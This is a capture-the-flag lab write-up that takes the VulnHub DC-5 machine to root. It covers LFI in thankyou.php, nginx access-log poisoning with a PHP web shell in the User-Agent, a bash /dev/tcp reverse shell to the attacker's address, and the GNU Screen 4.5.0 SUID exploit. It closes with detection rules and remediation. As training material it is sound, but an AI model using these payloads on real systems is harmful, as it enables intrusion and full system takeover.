---
title: "DC-5: LFI to RCE via nginx Log Poisoning, Root through GNU Screen 4.5.0"
type: lab
section: "Extra practice: EH practical exam prep"
source: VulnHub
attack: [T1595.001, T1190, T1059.004, T1105, T1068, T1574.006]
tools: [netdiscover, Nmap, curl, netcat, SearchSploit, Python http.server]
tags: [vulnhub, boot2root, lfi, log-poisoning, suid, privilege-escalation]
---

# DC-5: LFI to RCE via nginx Log Poisoning, Root through GNU Screen 4.5.0

## Objective

Fully compromise DC-5 (VulnHub) from my own Kali machine on a VirtualBox host-only network. The box has one flag and needs root.

## Environment

- Attacker: Kali Linux, 192.168.56.102 (VirtualBox host-only network)
- Target: DC-5 (VulnHub), 192.168.56.117, mapped to `dc-5` in `/etc/hosts`

## What I did

1. Found the target with a netdiscover ARP scan, added `192.168.56.117 dc-5` to `/etc/hosts` and ran a service scan (`-A` covers Nmap's 1,000 most common ports):
   ```
   nmap -A dc-5
   ```
   Two services: 80 (nginx 1.6.2) and 111 (rpcbind).

2. The site is a simple brochure page (Home, Solutions, About Us, FAQ, Contact) with a contact form. Submitting the form leads to `thankyou.php`, with the fields passed as GET parameters. The footer there says 2020, while the home page says 2019, which suggests that the footer is loaded separately.

3. Tested `thankyou.php` for local file inclusion (LFI) with a `file` parameter:
   ```
   http://dc-5/thankyou.php?file=/etc/passwd
   ```
   The page returned the whole password file, with no login needed.

4. Looked for a log file I could both read and write to, so that I could put PHP code in the log and run it through the LFI (log poisoning). I tried the nginx **error log** first: `/var/log/nginx/error.log` was readable through the LFI, but the PHP code I had sent as the `file` parameter appeared as plain text and didn't run.

5. Sent the PHP code in the request path instead, as a raw request:
   ```
   printf "GET /<?php system(\$_GET['cmd']); ?> HTTP/1.1\r\nHost: dc-5\r\n\r\n" | nc dc-5 80
   ```
   The server answered 404. I then requested the error log again with `cmd=id`, but this route didn't give me a shell.

6. Switched to the **access log**, which records each visitor's User-Agent. Sent the PHP code as the User-Agent, then included the access log with a reverse shell as `cmd`:
   ```
   rlwrap nc -lvnp 4444          # listener on Kali
   curl -A "<?php system(\$_GET['cmd']); ?>" http://dc-5/
   curl "http://dc-5/thankyou.php?file=/var/log/nginx/access.log&cmd=bash+-c+'bash+-i+>%26+/dev/tcp/192.168.56.102/4444+0>%261'"
   ```
   This worked, and I got a shell as `www-data`.

7. Basic enumeration as `www-data`:
   ```
   export TERM=xterm-256color
   sudo -l          # "sudo: command not found"
   find / -perm -u=s -type f 2>/dev/null
   ```
   The SUID list included `/bin/screen-4.5.0`, a copy of GNU Screen that runs as root.

8. GNU Screen 4.5.0 has a known local root exploit (CVE-2017-5618, EDB-41154). Fetched the public script and copied it across:
   ```
   searchsploit -m linux/local/41154.sh
   python3 -m http.server 8080                    # on Kali
   wget http://192.168.56.102:8080/41154.sh       # on dc-5, in /tmp
   chmod 755 41154.sh
   ./41154.sh
   ```

9. The exploit builds a small shared library and a root shell program. It then uses SUID Screen's log-file option to create `/etc/ld.so.preload`, which makes every new program load that library. When Screen ran again as root, so did the library's code. The result was a root shell, confirmed with `whoami`.

10. Read `/root/thisistheflag.txt`, the box's own congratulations message.

## What I found

- `thankyou.php` includes whatever path is given in the `file` parameter, with no login and no validation.
- The web server account could read the nginx logs. That turned file inclusion into remote code execution, because an attacker can choose part of what gets logged (here, the User-Agent).
- An SUID root copy of GNU Screen 4.5.0 was left on the box, and a public exploit turns it into root (CVE-2017-5618).

## How I found it

**Recon and LFI**

![ARP scan of the host-only network](images/dc5/01.png)
![/etc/hosts entry for dc-5](images/dc5/02.png)
![nmap -A against 192.168.56.117 — nginx and rpcbind only](images/dc5/03.png)
![the DC-5 brochure homepage](images/dc5/04.png)
![the Contact form](images/dc5/05.png)
![thankyou.php echoing submitted fields back as GET parameters](images/dc5/06.png)
![LFI confirmed — /etc/passwd read via the file parameter](images/dc5/07.png)
![FAQ page footer leaking the nginx error log path](images/dc5/08.png)
![raw TCP probe confirming a 404 baseline for the PHP payload request](images/dc5/09.png)
![curl request poisoning the nginx error log with the thankyou.php endpoint](images/dc5/10.png)

**Log poisoning to RCE and a shell**

![probing the PHP-filter style request that will be logged](images/dc5/11.png)
![viewing the nginx source via curl to confirm page structure](images/dc5/12.png)
![raw-socket request poisoning the error log with a PHP web shell payload](images/dc5/13.png)
![netcat listener ready for the reverse shell callback](images/dc5/14.png)
![LFI including the poisoned log, confirming the embedded PHP renders](images/dc5/15.png)
![curl request poisoning the log with the reverse-shell command this time](images/dc5/16.png)
![shell caught as www-data](images/dc5/17.png)

**Privilege escalation to root**

![TERM fix, sudo unavailable, find turning up /bin/screen-4.5.0 SUID root](images/dc5/18.png)
![searchsploit — GNU Screen 4.5.0 local privilege escalation (EDB-41154)](images/dc5/19.png)
![ls -la /var — scoping writable/world paths before running the exploit](images/dc5/20.png)
![Python HTTP server on Kali, serving the exploit](images/dc5/21.png)
![wget pulling 41154.sh onto dc-5](images/dc5/22.png)
![running the exploit — root shell obtained](images/dc5/23.png)
![root shell, flag file read](images/dc5/24.png)

## Mistakes and corrections

- **Error log first, access log second.** My first attempts at log poisoning went through the nginx error log and didn't give me a shell. What worked was the access log, with the PHP code in the User-Agent header. The access log records the User-Agent of every request, so it is the simpler target.

## MITRE ATT&CK mapping

| Tactic | Technique | How it applies here |
|---|---|---|
| Reconnaissance | [T1595.001 Active Scanning: Scanning IP Blocks](https://attack.mitre.org/techniques/T1595/001/) | netdiscover host sweep and Nmap service scan |
| Initial Access | [T1190 Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/) | LFI in `thankyou.php`, turned into code execution through the access log |
| Execution | [T1059.004 Command and Scripting Interpreter: Unix Shell](https://attack.mitre.org/techniques/T1059/004/) | Reverse shell as `www-data` |
| Command and Control | [T1105 Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/) | Exploit script downloaded from Kali with `wget` |
| Privilege Escalation | [T1068 Exploitation for Privilege Escalation](https://attack.mitre.org/techniques/T1068/) | GNU Screen 4.5.0 local root flaw (CVE-2017-5618) |
| Execution | [T1574.006 Hijack Execution Flow: Dynamic Linker Hijacking](https://attack.mitre.org/techniques/T1574/006/) | Malicious library loaded through `/etc/ld.so.preload` |

## Detection

- **File inclusion:** requests to `thankyou.php` with a `file` parameter that contains an absolute path (`/etc/`, `/var/log/`) or `../`. A contact confirmation page has no reason to accept a file path.
- **Log poisoning:** any request with `<?php` in the path, the parameters or the User-Agent. It is visible in the access log and easy to block with a WAF.
- **Reverse shell:** the PHP or web server process starting `bash` or `sh`, with an outbound connection to a new address.
- **SUID Screen:** a regular audit of SUID files against a known-good baseline would have found this copy before it was used. At runtime, Screen has no reason to write to `/etc/ld.so.preload`.

Example Sigma rule for the `/etc/ld.so.preload` write. The syntax has been checked with `sigma check`, but I haven't tested it against real logs.

```yaml
title: Creation of the Ld.so.preload File
id: 659fe083-ef88-4cba-bb4c-619204998476
status: experimental
description: Detects a write to /etc/ld.so.preload, which forces a library into every new process, as in the GNU Screen 4.5.0 local root exploit.
tags:
    - attack.privilege-escalation
    - attack.t1068
    - attack.execution
    - attack.t1574.006
logsource:
    category: file_event
    product: linux
detection:
    selection:
        TargetFilename: '/etc/ld.so.preload'
    condition: selection
falsepositives:
    - Software that uses ld.so.preload on purpose, such as some monitoring agents (rare, allow-list it)
level: high
```

## Fix/remediation

- Remove the `file` parameter, or map a short list of allowed names to files on the server. Never pass user input to `include`.
- Don't let the PHP process read the web server's logs, and set `open_basedir` to limit which paths PHP can open.
- Remove the SUID copy of Screen, and update Screen to 4.5.1 or later.
- Audit SUID files regularly and monitor `/etc/ld.so.preload` for changes.

## Tools used

netdiscover, Nmap, curl, raw requests through netcat, rlwrap, SearchSploit, Python's built-in HTTP server and the public GNU Screen 4.5.0 exploit (EDB-41154).

---

[← DC-4](lab-dc4.md) · [All EH practical exam prep labs](README.md) · [DC-6 →](lab-dc6.md)
